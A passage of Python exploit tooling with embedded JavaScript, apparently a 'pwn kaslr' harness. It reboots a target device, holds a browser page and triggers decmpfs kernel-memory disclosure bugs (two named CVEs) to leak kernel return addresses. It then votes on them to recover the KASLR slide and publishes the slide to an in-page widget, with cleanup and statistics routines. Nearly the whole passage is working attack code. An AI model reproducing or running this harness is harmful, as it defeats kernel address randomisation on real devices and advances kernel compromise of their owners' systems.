  var s=window.sys, k=s&&s.kaslr;
  if(!k)return JSON.stringify({error:"no-kaslr"});
  var cr=k.containerPath();
  if(!cr||!cr.ok)return JSON.stringify({error:"container"});
  var dir=cr.root+"/tmp";
  function bf(){try{var st=s.statfs(dir);return st?{bfree:Number(st.bfree),bsize:Number(st.bsize)||4096}:null;}catch(e){return null;}}
  var before=bf();
  var ls=(typeof s.listdir==="function")?s.listdir(dir):null;
  var arr=(ls&&ls.entries)||[];
  var matched=[];
  for(var i=0;i<arr.length;i++){
    var e=arr[i];
    if(!e||e.type!=="file"||!/^ncpress/.test(e.name||""))continue;
    matched.push(e.name);
  }
  var maxFiles=__MAX_FILES__;
  var todo=matched.slice(0,maxFiles);
  var truncated=0, errors=[];
  for(var j=0;j<todo.length;j++){
    var p=dir+"/"+todo[j];
    try{
      var tr=k.truncatePath(p,1);
      if(tr&&tr.ok)truncated++;
      else if(errors.length<8)errors.push({n:todo[j],e:tr&&tr.e});
    }catch(e2){if(errors.length<8)errors.push({n:todo[j],e:String(e2)});}
  }
  var after=bf();
  return JSON.stringify({matched:matched.length,truncated:truncated,
    bfree_before:before?before.bfree:null,bfree_after:after?after.bfree:null,
    errors:errors});
}catch(e){return JSON.stringify({error:String(e&&e.stack||e)});}})()'''


def cleanup_after_run(max_files=None):
    """Best-effort bounded post-run sweep of leftover ncpress* on old page."""
    if not CLEANUP:
        return {"enabled": False, "skipped": True, "matched": 0,
                "truncated": 0, "bfree_before": None, "bfree_after": None}
    limit = CLEANUP_MAX_FILES if max_files is None else int(max_files)
    expr = CLEANUP_EXPR.replace("__MAX_FILES__", str(max(0, limit)))
    res = w18(expr, timeout=25, needle=LAST_NEEDLE.get("needle", ""))
    if not isinstance(res, dict) or res.get("error") or res.get("e"):
        log("cleanup skipped safely: %s" % json.dumps(res)[:200])
        return {"enabled": True, "skipped": True,
                "error": (res or {}).get("error") if isinstance(res, dict) else "bad-result",
                "matched": 0, "truncated": 0,
                "bfree_before": None, "bfree_after": None}
    out = {
        "enabled": True, "skipped": False,
        "matched": int(res.get("matched") or 0),
        "truncated": int(res.get("truncated") or 0),
        "bfree_before": res.get("bfree_before"),
        "bfree_after": res.get("bfree_after"),
        "errors": res.get("errors") or [],
    }
    log("cleanup matched=%s truncated=%s bfree %s->%s" % (
        out["matched"], out["truncated"], out["bfree_before"],
        out["bfree_after"]))
    return out


def extract_returns(chain_details):
    vals = []
    seen = set()
    for d in chain_details or []:
        for lk in (d.get("links") or []):
            raw = lk.get("retLo") if lk.get("retLo") is not None else lk.get("ret")
            if raw is None:
                continue
            try:
                v = int(str(raw), 16) & 0xffffffff
            except Exception:
                continue
            if v <= 0xffff:
                continue
            if v not in seen:
                seen.add(v)
                vals.append(v)
    return vals


def host_vote(returns):
    OUT.mkdir(parents=True, exist_ok=True)
    rf = OUT / "overnight_returns.txt"
    rf.write_text("".join("0x%08x\n" % v for v in returns))
    rc, out, err = run_capture([PY, str(HOST_VOTER), KC, "--words", str(rf), "--data", "--json"],
                               timeout=120, cwd=REPO)
    if rc != 0:
        return {"error": "voter-rc-%s" % rc, "stderr": (err or out)[-300:]}
    try:
        vote = json.loads(out)
    except Exception as exc:
        return {"error": "voter-json-%r" % (exc,), "stdout": (out or "")[-300:]}
    if not isinstance(vote, dict):
        return {"error": "voter-bad-type"}
    got_uuid = str(vote.get("kernel_uuid") or "").strip().upper()
    want_uuid = str(EXPECTED_KC_UUID or "").strip().upper()
    if want_uuid and got_uuid != want_uuid:
        return {
            "error": "kernel-uuid-mismatch",
            "expected_kernel_uuid": want_uuid,
            "kernel_uuid": got_uuid,
            "best_slide": vote.get("best_slide"),
            "best_votes": vote.get("best_votes"),
            "runner_up_votes": vote.get("runner_up_votes"),
            "top": vote.get("top") or [],
        }
    return vote


def _slide_int(v):
    if isinstance(v, bool):
        return None
    if isinstance(v, int):
        return v
    if isinstance(v, float) and v.is_integer():
        return int(v)
    if isinstance(v, str):
        s = v.strip()
        try:
            return int(s, 0)
        except ValueError:
            try:
                return int(s, 16)
            except ValueError:
                return None
    return None


def verify_publish_result(pub, slide_hex, boot):
    if not isinstance(pub, dict) or pub.get("err") or pub.get("error"):
        return False
    slide = int(slide_hex, 16)
    expected_widget = "0x%08x" % slide
    parent = pub.get("parent") if isinstance(pub.get("parent"), dict) else {}
    iframe = pub.get("iframe") if isinstance(pub.get("iframe"), dict) else {}
    parent_slide = _slide_int(parent.get("slide"))
    iframe_slide = _slide_int(iframe.get("slide"))
    widget_ok = pub.get("widgetK") == expected_widget
    parent_boot = parent.get("boot")
    iframe_boot = iframe.get("boot")
    boot_ok = (parent_boot == boot and iframe_boot == boot)
    return bool(parent_slide == slide and iframe_slide == slide and
                widget_ok and boot_ok)


def publish_slide(slide_hex, votes, runner_votes, runner_slide_hex, boot, word_count, chain_count):
    slide = int(slide_hex, 16)
    runner = int(runner_slide_hex, 16) if runner_slide_hex else None
    rec = {"slide": slide, "votes": votes, "runnerUpVotes": runner_votes,
           "runnerUpSlide": runner, "boot": boot, "wordCount": word_count,
           "chainCount": chain_count, "xattrMode": XATTR_MODE,
           "cve": xattr_meta()["cve"]}
    expr = r'''(()=>{try{
      var rec = %s;
      var f=document.getElementById("nc8x-hb-frame");
      var d=f?f.contentDocument:null, w=f?f.contentWindow:null;
      var fn = (typeof window.setKaslrSlide === "function") ? window.setKaslrSlide :
               (w && typeof w.setKaslrSlide === "function" ? w.setKaslrSlide : null);
      if (fn) fn(rec); else { window.kaslrSlide=rec; if(w) w.kaslrSlide=rec; }
      if (w && w.refreshKaslrWidget) { try { w.refreshKaslrWidget(); } catch(e){} }
      if (w && w.updateKaslrSlideUI) { try { w.updateKaslrSlideUI(); } catch(e){} }
      return JSON.stringify({
        parent: window.kaslrSlide || null,
        iframe: w ? (w.kaslrSlide || null) : null,
        parentBoot: window.kaslrSlide ? window.kaslrSlide.boot : null,
        iframeBoot: (w && w.kaslrSlide) ? w.kaslrSlide.boot : null,
        widgetK: d && d.getElementById("wKaslr") ? d.getElementById("wKaslr").textContent : null,
        widgetFoot: d && d.getElementById("wFoot") ? d.getElementById("wFoot").textContent : null,
        widgetS: d && d.getElementById("wS") ? d.getElementById("wS").textContent : null
      });
    }catch(e){return JSON.stringify({err:String(e&&e.stack||e)});}})()''' % json.dumps(rec)
    return w18(expr, timeout=25, needle=LAST_NEEDLE["needle"])


def read_records():
    recs = []
    if STATS.exists():
        for line in STATS.read_text().splitlines():
            line = line.strip()
            if not line:
                continue
            try:
                recs.append(json.loads(line))
            except Exception:
                pass
    return recs


def _median(xs):
    ys = sorted(xs)
    n = len(ys)
    if not n:
        return None
    if n % 2:
        return ys[n // 2]
    return (ys[n // 2 - 1] + ys[n // 2]) / 2.0


def _p90(xs):
    ys = sorted(xs)
    n = len(ys)
    if not n:
        return None
    idx = max(0, min(n - 1, int(math.ceil(0.9 * n)) - 1))
    return ys[idx]


def update_summary():
    recs = read_records()
    cycles = len(recs)
    holds_ok = sum(1 for r in recs if r.get("hold_ok"))
    hold_fail = sum(1 for r in recs if not r.get("hold_ok"))
    slide_recs = [r for r in recs if r.get("slide")]
    page_total = sum(len(r.get("pages") or []) for r in recs)
    page_misses = sum(1 for r in recs for p in (r.get("pages") or []) if p.get("result") != "slide")
    page_errors = sum(1 for r in recs for p in (r.get("pages") or []) if p.get("error"))
    slide_pages = sum(1 for r in recs for p in (r.get("pages") or [])
                      if p.get("result") == "slide")
    boot_secs = [r.get("boot_seconds") for r in recs if isinstance(r.get("boot_seconds"), (int, float))]
    hold_secs = [r.get("hold_seconds") for r in recs if isinstance(r.get("hold_seconds"), (int, float))]
    slide_secs = []
    slide_capture_secs = []
    slide_vote_secs = []
    slide_publish_secs = []
    boot_to_hold_secs = []
    hold_to_slide_secs = []
    hit_samples = []
    boot_outcomes = {}
    hold_verdicts = {}
    for r in recs:
        if isinstance(r.get("boot_seconds"), (int, float)) and isinstance(r.get("hold_seconds"), (int, float)):
            boot_to_hold_secs.append(r["boot_seconds"] + r["hold_seconds"])
        outcome = r.get("boot_outcome")
        if not outcome:
            outcome = "GOOD" if r.get("hold_ok") else "UNKNOWN"
        boot_outcomes[outcome] = boot_outcomes.get(outcome, 0) + 1
        hv_list = r.get("hold_verdicts")
        if isinstance(hv_list, list) and hv_list:
            for item in hv_list:
                v = (item.get("verdict") if isinstance(item, dict)
                     else str(item))
                if v:
                    hold_verdicts[v] = hold_verdicts.get(v, 0) + 1
        elif r.get("hold_verdict"):
            v = str(r.get("hold_verdict"))
            hold_verdicts[v] = hold_verdicts.get(v, 0) + 1
        for p in (r.get("pages") or []):
            hs = p.get("hit_sample")
            if hs is None and p.get("result") == "slide":
                hs = r.get("hit_sample")
            if isinstance(hs, (int, float)):
                hit_samples.append(hs)
    for r in slide_recs:
        for p in (r.get("pages") or []):
            if p.get("result") == "slide":
                if isinstance(p.get("duration_s"), (int, float)):
                    slide_secs.append(p["duration_s"])
                if isinstance(p.get("capture_seconds"), (int, float)):
                    slide_capture_secs.append(p["capture_seconds"])
                if isinstance(p.get("vote_seconds"), (int, float)):
                    slide_vote_secs.append(p["vote_seconds"])
                if isinstance(p.get("publish_seconds"), (int, float)):
                    slide_publish_secs.append(p["publish_seconds"])
        t0 = _parse_iso_epoch(r.get("hold_ok_at"))
        t1 = _parse_iso_epoch(r.get("ended_at"))
        if t0 is not None and t1 is not None and t1 >= t0:
            hold_to_slide_secs.append(round(t1 - t0, 2))
    slides = [{"boot_session": r.get("boot_session"), "slide": r.get("slide"),
               "votes": r.get("votes"), "runner_up_votes": r.get("runner_up_votes"),
               "runner_up_slide": r.get("runner_up_slide"), "S": r.get("S"),
               "page_attempts": len(r.get("pages") or []),
               "hit_sample": r.get("hit_sample"),
               "publish_verified": r.get("publish_verified"),
               "at": r.get("ended_at")} for r in slide_recs]
    def avg(xs):
        return round(sum(xs) / len(xs), 2) if xs else None
    good_boots = boot_outcomes.get("GOOD", 0)
    d_zero_count = boot_outcomes.get("D_ZERO", 0)
    total_replicates = page_total
    boots_reused = sum(1 for r in recs
                       if isinstance(r.get("replicate_count"), int)
                       and r["replicate_count"] > 1)
    hit_hist = {}
    for hs in hit_samples:
        b = (int(hs) // 25) * 25
        key = "%d-%d" % (max(1, b), b + 24) if b > 0 else "1-25"
        hit_hist[key] = hit_hist.get(key, 0) + 1
    med_t2s = _median(hold_to_slide_secs)
    p90_t2s = _p90(hold_to_slide_secs)
    summary = {
        "updated_at": now_iso(),
        "cycles": cycles,
        "holds_ok": holds_ok,
        "hold_failures": hold_fail,
        "slides_found": len(slide_recs),
        "boots_without_slide": cycles - len(slide_recs),
        "total_page_attempts": page_total,
        "total_replicates": total_replicates,
        "replicates_slid": slide_pages,
        "replicate_hit_rate": (round(slide_pages / page_total, 4)
                               if page_total else None),
        "boots_reused": boots_reused,
        "avg_replicates_per_boot": (round(total_replicates / cycles, 2)
                                    if cycles else None),
        "page_misses": page_misses,
        "page_errors": page_errors,
        "unique_slides": sorted(set(str(r.get("slide")) for r in slide_recs)),
        "avg_boot_seconds": avg(boot_secs),
        "avg_hold_seconds": avg(hold_secs),
        "avg_boot_to_hold_seconds": avg(boot_to_hold_secs),
        "avg_slide_page_seconds": avg(slide_secs),
        "avg_slide_capture_seconds": avg(slide_capture_secs),
        "avg_slide_vote_seconds": avg(slide_vote_secs),
        "avg_slide_publish_seconds": avg(slide_publish_secs),
        "avg_hold_to_slide_seconds": avg(hold_to_slide_secs),
        "avg_hold_ok_to_slide_seconds": avg(hold_to_slide_secs),
        "median_time_to_slide_seconds": round(med_t2s, 2) if med_t2s is not None else None,
        "p90_time_to_slide_seconds": round(p90_t2s, 2) if p90_t2s is not None else None,
        "boot_outcomes": boot_outcomes,
        "boot_good_rate": (round(good_boots / cycles, 4) if cycles else None),
        "d_zero_count": d_zero_count,
        "d_zero_rate": (round(d_zero_count / cycles, 4) if cycles else None),
        "hold_verdicts": hold_verdicts,
        "hit_samples": sorted(hit_samples),
        "hit_sample_distribution": {
            "count": len(hit_samples),
            "samples": sorted(hit_samples),
            "buckets": hit_hist,
            "median": (round(_median(hit_samples), 2)
                       if hit_samples else None),
            "p90": (round(_p90(hit_samples), 2) if hit_samples else None),
        },
        "hit_sample_median": (round(_median(hit_samples), 2)
                              if hit_samples else None),
        "hit_sample_p90": (round(_p90(hit_samples), 2)
                           if hit_samples else None),
        "slides": slides,
    }
    tmp = SUMMARY.with_suffix(".json.tmp")
    tmp.write_text(json.dumps(summary, indent=2, sort_keys=True))
    os.replace(tmp, SUMMARY)
    return summary


def append_record(rec):
    with open(STATS, "a") as fh:
        fh.write(json.dumps(rec, sort_keys=True) + "\n")
        fh.flush()
        os.fsync(fh.fileno())
    if rec.get("slide"):
        with open(SLIDES, "a") as fh:
            fh.write(json.dumps({
                "at": rec.get("ended_at"), "boot_session": rec.get("boot_session"),
                "slide": rec.get("slide"), "votes": rec.get("votes"),
                "runner_up_votes": rec.get("runner_up_votes"),
                "runner_up_slide": rec.get("runner_up_slide"), "S": rec.get("S"),
                "page_attempts": len(rec.get("pages") or []),
                "hit_sample": rec.get("hit_sample"),
                "publish_verified": rec.get("publish_verified"),
                "publish_boot_match": rec.get("publish_boot_match"),
                "boot_outcome": rec.get("boot_outcome"),
                "page_records": rec.get("pages") or [],
            }, sort_keys=True) + "\n")
            fh.flush()
            os.fsync(fh.fileno())
    return update_summary()


def build_parser():
    p = argparse.ArgumentParser(
        prog="pwn kaslr",
        description="KASLR slide recovery for Air: use current boot, get "
                    "hold, recover slide, hold page/slide (or --overnight "
                    "reboot loop)")
    p.add_argument("--overnight", action="store_true",
                   help="opt-in reboot-per-boot loop (old overnight mode; "
                        "default is current-boot recovery + hold)")
    p.add_argument("--no-hold", dest="hold", action="store_false",
                   default=True,
                   help="exit after a verified slide instead of holding it")
    p.add_argument("--max-cycles", type=int, default=MAX_CYCLES,
                   help="max boot cycles in --overnight mode (0 = unbounded; "
                        "default %s)" % MAX_CYCLES)
    p.add_argument("--replicates-per-boot", "--max-pages",
                   dest="replicates_per_boot", type=int,
                   default=REPLICATES_PER_BOOT,
                   help="fresh-hold replicates per good boot (default %s)"
                        % REPLICATES_PER_BOOT)
    p.add_argument("--max-samples", type=int, default=MAX_SAMPLES,
                   help="fresh_churn maxSamples (default %s, max 300)"
                        % MAX_SAMPLES)
    p.add_argument("--pace-ms", type=int, default=PACE_MS,
                   help="fresh_churn draw pace in ms (default %s)" % PACE_MS)
    pf = p.add_mutually_exclusive_group()
    pf.add_argument("--preflight", dest="preflight", action="store_true",
                    default=PREFLIGHT,
                    help="enable fast preflight boot draw gate (default off)")
    pf.add_argument("--no-preflight", dest="preflight", action="store_false",
                    help="disable preflight boot draw gate")
    p.add_argument("--recover-timeout", type=float, default=RECOVER_TIMEOUT,
                   help="recover attempt timeout seconds (default %.0f)"
                        % RECOVER_TIMEOUT)
    p.add_argument("--max-bad-boots", type=int, default=MAX_BAD_BOOTS,
                   help="stop cleanly after N bad boots (0 = unbounded)")
    p.add_argument("--hold-attempts", type=int, default=HOLD_ATTEMPTS,
                   help="bounded recover retries per boot (default %s)"
                        % HOLD_ATTEMPTS)
    cl = p.add_mutually_exclusive_group()
    cl.add_argument("--cleanup", dest="cleanup", action="store_true",
                    default=CLEANUP,
                    help="post-run bounded ncpress* cleanup (default on)")
    cl.add_argument("--no-cleanup", dest="cleanup", action="store_false",
                    help="disable post-run cleanup")
    p.add_argument("--expected-kc-uuid", default=EXPECTED_KC_UUID,
                   help="expected kernelcache UUID for host vote assertion "
                        "(default %s)" % EXPECTED_KC_UUID)
    p.add_argument("--kernelcache", default=None, metavar="PATH",
                   help="explicit decompressed kernelcache path (manual/legacy "
                        "override; skips auto-fetch)")
    p.add_argument("--no-fetch", action="store_true",
                   help="fail if the kernelcache cache is missing/invalid "
                        "instead of auto-downloading it")
    p.add_argument("--force-fetch", action="store_true",
                   help="re-download the pinned kernelcache into the cache "
                        "even if a valid cached copy exists")
    p.add_argument("--bug", "--decmpfs-mode", dest="bug",
                   type=lambda s: str(s).strip().lower(),
                   choices=("lzfse", "lzbitmap"), default=XATTR_MODE,
                   help="decmpfs kernel-memory disclosure to use: lzfse "
                        "(CVE-2026-132470, default) or lzbitmap "
                        "(CVE-2026-113910)")
    p.add_argument("--plan", "--dry-run", dest="plan", action="store_true",
                   help="print planned actions and config; no device calls")
    p.add_argument("--udid", default=None,
                   help="device UDID (default: W18_UDID or built-in Air UDID)")
    return p


def apply_config(args):
    global MAX_CYCLES, REPLICATES_PER_BOOT, MAX_PAGES, MAX_SAMPLES, PACE_MS
    global PREFLIGHT, RECOVER_TIMEOUT, MAX_BAD_BOOTS, HOLD_ATTEMPTS
    global MAX_HOLD_ATTEMPTS, CLEANUP, EXPECTED_KC_UUID, UDID, XATTR_MODE
    if getattr(args, "udid", None):
        UDID = str(args.udid).strip()
    bug = getattr(args, "bug", None)
    if bug is not None:
        nm = _norm_xattr_mode(bug)
        if not nm:
            raise ValueError("bad --bug value %r (use lzfse or lzbitmap)" % (bug,))
        XATTR_MODE = nm
    MAX_CYCLES = max(0, int(args.max_cycles))
    REPLICATES_PER_BOOT = max(1, int(args.replicates_per_boot))
    MAX_PAGES = REPLICATES_PER_BOOT
    MAX_SAMPLES = max(1, min(300, int(args.max_samples)))
    PACE_MS = max(0, int(args.pace_ms))
    PREFLIGHT = bool(args.preflight)
    RECOVER_TIMEOUT = max(1.0, float(args.recover_timeout))
    MAX_BAD_BOOTS = max(0, int(args.max_bad_boots))
    HOLD_ATTEMPTS = max(1, int(args.hold_attempts))
    MAX_HOLD_ATTEMPTS = HOLD_ATTEMPTS
    CLEANUP = bool(args.cleanup)
    EXPECTED_KC_UUID = str(args.expected_kc_uuid or "").strip().upper()


def print_plan(overnight=False, hold=True):
    print("KASLR plan (dry-run; no device/server calls)")
    print("  mode=%s hold_after_slide=%s"
          % ("overnight" if overnight else "current-boot", bool(hold)))
    print("  max_cycles=%s replicates_per_boot=%s max_samples=%s pace_ms=%s"
          % (MAX_CYCLES, REPLICATES_PER_BOOT, MAX_SAMPLES, PACE_MS))
    print("  preflight=%s recover_timeout=%.0fs max_bad_boots=%s hold_attempts=%s"
          % (PREFLIGHT, RECOVER_TIMEOUT, MAX_BAD_BOOTS, HOLD_ATTEMPTS))
    print("  cleanup=%s expected_kc_uuid=%s"
          % (CLEANUP, EXPECTED_KC_UUID))
    xm = xattr_meta()
    print("  xattr_mode=%s (%s) plain=%s xattr_bytes=%s"
          % (XATTR_MODE, xm["cve"], xm["plain"], xm["xattr_bytes"]))
    print("  kernelcache=%s" % KC)
    print("  out=%s data=%s" % (OUT, DATA_DIR))
    if overnight:
        print("  actions: reboot -> [preflight] -> restart_server -> "
              "recover_hold (classify HOLD_OK/D_ZERO/BOOT_MISMATCH/RELOAD/"
              "TIMEOUT/OTHER) -> page_ready -> for replicate 1..%s: "
              "fresh_run(%s samples, %s ms) -> cleanup_after_run -> [chain: "
              "host_vote(uuid check) -> verify_before_publish(boot/S/marker) "
              "-> setKaslrSlide -> verify_publish + post boot] -> "
              "fresh_hold_after_page(blank + recover + boot/S verify) -> "
              "stats/summary/reboot"
              % (REPLICATES_PER_BOOT, MAX_SAMPLES, PACE_MS))
    else:
        print("  actions: current boot (NO initial reboot) -> ensure_server "
              "(reuse healthy :8443) -> reuse existing held page or "
              "recover_hold on current boot (classify HOLD_OK/D_ZERO/"
              "BOOT_MISMATCH/RELOAD/TIMEOUT/OTHER; no reboot on bad boot) -> "
              "page_ready -> for replicate 1..%s: fresh_run(%s samples, "
              "%s ms) -> cleanup_after_run -> [chain: host_vote(uuid check) "
              "-> verify_before_publish(boot/S/marker) -> setKaslrSlide -> "
              "verify_publish + post boot] -> fresh_hold_after_page(blank + "
              "recover + boot/S verify) -> %s"
              % (REPLICATES_PER_BOOT, MAX_SAMPLES, PACE_MS,
                 "hold page/slide (no reboot)" if hold else
                 "exit after publish (--no-hold)"))


def run_cycle(cycle, rec):
    """One boot cycle. Returns (rec, boot_bad)."""
    old_boot = wait_boot_id(4, 2.0)
    if not old_boot:
        rec.update({
            "error": "device_not_found",
            "detail": "no matching device / BootSessionID unreadable",
            "boot_outcome": "DEVICE_NOT_FOUND",
        })
        log("cycle %s no matching device / BootSessionID unreadable "
            "(udid=%s); not rebooting" % (cycle, UDID))
        return rec, True
    rec["rebooted_from"] = old_boot
    t_boot = time.time()
    boot = reboot_and_wait(old_boot)
    rec["boot_session"] = boot
    rec["boot_seconds"] = round(time.time() - t_boot, 2)
    rec["boot_reused"] = False
    rec["replicates"] = 0
    rec["replicate_count"] = 0
    rec["boot_outcome"] = "UNKNOWN"

    if PREFLIGHT:
        pf = preflight_probe()
        rec["preflight"] = pf
        rec["probeD"] = pf.get("d") or ""
        v = pf.get("verdict")
        if v == "BAD-DRAW":
            rec["boot_outcome"] = "BAD-DRAW"
            rec["error"] = "boot_bad"
            log("cycle %s BAD-DRAW boot=%s probeD=%s" % (
                cycle, boot, rec.get("probeD") or "none"))
            return rec, True
        if v == "GOOD":
            rec["boot_outcome"] = "GOOD"

    base = restart_server()
    rec["server_base"] = base

    hold_ok = False
    pinfo = None
    rec["hold_verdicts"] = []
    last_verdict = "OTHER"
    last_detail = ""
    for ha in range(1, HOLD_ATTEMPTS + 1):
        rec["hold_attempts"] = ha
        rec["hold_started_at"] = now_iso()
        t_hold = time.time()
        hres = recover_hold(base)
        last_verdict = hres.get("verdict") or "OTHER"
        last_detail = hres.get("detail") or ""
        rec["hold_verdict"] = last_verdict
        rec["hold_detail"] = last_detail
        rec["hold_verdicts"].append({
            "attempt": ha, "verdict": last_verdict,
            "detail": last_detail, "rc": hres.get("rc"),
        })
        if hres.get("probeD"):
            rec["probeD"] = hres.get("probeD")
        if hres.get("ok"):
            hold_ok = True
            pinfo = hres.get("info")
            rec["hold_ok"] = True
            rec["hold_ok_at"] = now_iso()
            rec["hold_seconds"] = round(time.time() - t_hold, 2)
            rec["S"] = pinfo.get("S") or ""
            rec["boot_outcome"] = "GOOD"
            break
        if last_verdict in ("D_ZERO", "BOOT_MISMATCH"):
            rec["boot_outcome"] = last_verdict
            log("cycle %s hold fast-fail verdict=%s boot=%s" % (
                cycle, last_verdict, boot))
            break
        log("cycle %s hold attempt %s/%s failed verdict=%s detail=%s" % (
            cycle, ha, HOLD_ATTEMPTS, last_verdict, last_detail))
    if not hold_ok:
        if rec.get("boot_outcome") not in ("D_ZERO", "BOOT_MISMATCH"):
            rec["boot_outcome"] = "HOLD_FAILED"
        rec["error"] = "hold_failed"
        return rec, True

    S_expected = rec.get("S") or ""
    rec, slide_success = run_replicates(cycle, rec, base, boot, pinfo, S_expected)
    return rec, False


def run_replicates(cycle, rec, base, boot, pinfo, S_expected):
    """Run one-replicate-per-fresh-hold captures on the current held boot."""
    slide_success = False
    runs_on_page = 0
    for pnum in range(1, REPLICATES_PER_BOOT + 1):
        p_rec = {"attempt": pnum, "replicate_index": pnum,
                 "started_at": now_iso()}
        t_page = time.time()
        if pnum == 1:
            pinfo = page_ready(45)
            if pinfo:
                p_rec["refresh_method"] = "initial"
        else:
            pinfo = None
            if runs_on_page < REPLICATES_PER_PAGE:
                pinfo = held_page_ready(boot, S_expected)
            if not pinfo:
                pinfo = refresh_hold_after_page(base, boot, S_expected)
                if pinfo:
                    runs_on_page = 0
                    p_rec["fresh_hold_after_page"] = True
            if pinfo:
                p_rec["refresh_method"] = pinfo.get("refresh_method")
            else:
                p_rec["error"] = "fresh_hold_failed"
                p_rec["result"] = "error"
                p_rec["duration_s"] = round(time.time() - t_page, 2)
                rec["pages"].append(p_rec)
                rec["error"] = "fresh_hold_failed"
                log("cycle %s replicate %s ERROR fresh_hold_failed" % (
                    cycle, pnum))
                break
        if not pinfo:
            p_rec["error"] = "page_not_ready"
            p_rec["result"] = "error"
            p_rec["duration_s"] = round(time.time() - t_page, 2)
            rec["pages"].append(p_rec)
            log("cycle %s replicate %s ERROR page_not_ready" % (cycle, pnum))
            if pnum == 1:
                rec["error"] = "page_not_ready"
                break
            continue

        p_rec["page_ready_at"] = now_iso()
        p_rec["page_ready_seconds"] = round(time.time() - t_page, 2)
        S = pinfo.get("S") or rec.get("S") or ""
        rec["S"] = S
        p_rec["S"] = S
        p_rec["capture_started_at"] = now_iso()
        runs_on_page += 1
        t_cap = time.time()
        fresh = fresh_run(S)
        p_rec["capture_done_at"] = now_iso()
        p_rec["capture_seconds"] = round(time.time() - t_cap, 2)
        p_rec["capture_transport"] = fresh.get("transport")
        p_rec["capture_wrapper_seconds"] = fresh.get(
            "wrapper_seconds", p_rec["capture_seconds"])
        p_rec["capture_inpage_elapsedMs"] = fresh.get("elapsedMs")
        rec["capture_transport"] = p_rec["capture_transport"]
        rec["capture_wrapper_seconds"] = p_rec["capture_wrapper_seconds"]
        rec["capture_inpage_elapsedMs"] = p_rec["capture_inpage_elapsedMs"]
        p_rec["fresh"] = {k: fresh.get(k) for k in
                          ("stop", "samples", "ok", "fail", "chainPages", "chainBest",
                           "words", "bandLos", "kptrMax", "cleanMax", "framePairs",
                           "stackPages", "foreign", "distinct", "dup", "err",
                           "abort", "elapsedMs", "error", "holdCheck", "bfree",
                           "snaps", "hitSample", "workers", "spawnFail",
                           "pressureCalls", "pressureBytes", "fastDraws",
                           "fastCalibrations", "fastFallbacks", "cleanSamples",
                           "xattrMode", "xattrBytes")
                          if k in fresh}
        p_rec["xattr_mode"] = XATTR_MODE
        p_rec["xattr_cve"] = xattr_meta()["cve"]
        rec["xattr_mode"] = XATTR_MODE
        rec["xattr_cve"] = xattr_meta()["cve"]
        chain_details = fresh.get("chainDetails") or []
        chain_found = bool(chain_details) or (fresh.get("chainPages", 0) > 0) or (fresh.get("chainBest", 0) >= 3)
        hit_sample = fresh.get("hitSample")
        if hit_sample is None:
            hit_sample = fresh.get("hit_sample")
        if hit_sample is not None:
            p_rec["hit_sample"] = hit_sample
            rec["hit_sample"] = hit_sample

        # Post-run cleanup on the old held page (never before a replicate).
        cleanup = cleanup_after_run()
        p_rec["cleanup"] = cleanup
        p_rec["bfree_before"] = cleanup.get("bfree_before")
        p_rec["bfree_after"] = cleanup.get("bfree_after")
        rec["cleanup"] = cleanup
        rec["bfree_before"] = cleanup.get("bfree_before")
        rec["bfree_after"] = cleanup.get("bfree_after")

        if fresh.get("error") or not chain_found:
            p_rec["result"] = "miss"
            p_rec["duration_s"] = round(time.time() - t_page, 2)
            rec["pages"].append(p_rec)
            log("cycle %s replicate %s miss stop=%s samples=%s chainPages=%s chainBest=%s err=%s" % (
                cycle, pnum, fresh.get("stop"), fresh.get("samples"),
                fresh.get("chainPages"), fresh.get("chainBest"), fresh.get("error")))
            continue

        returns = extract_returns(chain_details)
        p_rec["chain_returns"] = ["0x%08x" % v for v in returns]
        if not returns:
            p_rec["result"] = "no_returns"
            p_rec["duration_s"] = round(time.time() - t_page, 2)
            rec["pages"].append(p_rec)
            log("cycle %s replicate %s chain found but no returns" % (cycle, pnum))
            continue
        t_vote = time.time()
        vote = host_vote(returns)
        p_rec["vote_seconds"] = round(time.time() - t_vote, 2)
        p_rec["vote"] = vote
        if vote.get("error"):
            p_rec["result"] = "vote_error"
            p_rec["error"] = vote.get("error")
            p_rec["duration_s"] = round(time.time() - t_page, 2)
            rec["pages"].append(p_rec)
            rec["error"] = "vote_error:%s" % vote.get("error")
            log("cycle %s replicate %s VOTE ERROR %s expected_uuid=%s got=%s" % (
                cycle, pnum, vote.get("error"),
                vote.get("expected_kernel_uuid"), vote.get("kernel_uuid")))
            break
        slide_hex = vote.get("best_slide")
        votes = vote.get("best_votes", 0)
        runner_votes = vote.get("runner_up_votes", 0)
        top = vote.get("top") or []
        runner_slide_hex = top[1].get("slide") if len(top) > 1 else None
        decisive = bool(slide_hex) and votes >= 4 and (runner_votes == 0 or votes >= 2 * runner_votes or votes >= 6)
        p_rec["slide"] = slide_hex
        p_rec["votes"] = votes
        p_rec["runner_up_votes"] = runner_votes
        p_rec["runner_up_slide"] = runner_slide_hex
        p_rec["vote_top"] = top[:5]
        p_rec["decisive"] = decisive
        rec["vote_top"] = top[:5]
        if not decisive:
            p_rec["result"] = "nondecisive"
            p_rec["duration_s"] = round(time.time() - t_page, 2)
            rec["pages"].append(p_rec)
            log("cycle %s replicate %s chain found but vote nondecisive slide=%s votes=%s runner=%s" % (
                cycle, pnum, slide_hex, votes, runner_votes))
            continue

        pre = verify_before_publish(boot, S)
        p_rec["publish_boot_match"] = bool(pre.get("ok"))
        p_rec["publish_precheck"] = {
            "ok": pre.get("ok"), "boot_match": pre.get("boot_match"),
            "page_ok": pre.get("page_ok"), "marker_ok": pre.get("marker_ok"),
            "boot": pre.get("boot"), "page_S": pre.get("page_S"),
        }
        if not pre.get("ok"):
            p_rec["result"] = "publish_refused"
            p_rec["error"] = "publish_precheck_failed"
            p_rec["duration_s"] = round(time.time() - t_page, 2)
            rec["pages"].append(p_rec)
            rec["error"] = "publish_precheck_failed"
            rec["publish_boot_match"] = False
            log("cycle %s replicate %s PUBLISH REFUSED precheck=%s" % (
                cycle, pnum, json.dumps(p_rec["publish_precheck"])[:240]))
            break
        t_pub = time.time()
        pub = publish_slide(slide_hex, votes, runner_votes, runner_slide_hex,
                            boot, len(returns), len(chain_details))
        p_rec["publish_seconds"] = round(time.time() - t_pub, 2)
        p_rec["published"] = pub
        pub_ok = verify_publish_result(pub, slide_hex, boot)
        post_boot = get_boot_id()
        post_match = bool(post_boot and post_boot == boot)
        p_rec["publish_verified"] = bool(pub_ok and post_match)
        p_rec["publish_post_boot_match"] = post_match
        p_rec["publish_boot_after"] = post_boot
        p_rec["result"] = "slide"
        p_rec["duration_s"] = round(time.time() - t_page, 2)
        rec["pages"].append(p_rec)
